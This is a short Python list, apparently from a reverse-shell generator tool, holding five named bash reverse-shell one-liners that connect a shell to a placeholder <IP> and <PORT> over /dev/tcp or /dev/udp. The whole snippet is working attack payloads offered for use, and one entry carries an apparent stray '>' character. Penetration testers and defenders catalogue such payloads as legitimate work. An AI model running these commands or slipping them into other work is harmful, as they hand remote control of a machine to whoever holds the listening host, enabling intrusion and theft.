bash_payloads = [
    ("Bash -i", "<SHELL> -i >& /dev/tcp/<IP>/<PORT> 0>&1"),
    ("Bash 196", "0<&196;exec 196<>/dev/tcp/<IP>/<PORT>>; <SHELL> <&196 >&196 2>&196"),
    ("Bash read line", "exec 5<>/dev/tcp/<IP>/<PORT>;cat <&5 | while read line; do $line 2>&5 >&5; done"),
    ("Bash 5", "<SHELL> -i 5<> /dev/tcp/<IP>/<PORT> 0<&5 1>&5 2>&5"),
    ("Bash udp", "<SHELL> -i >& /dev/udp/<IP>/<PORT> 0>&1")
]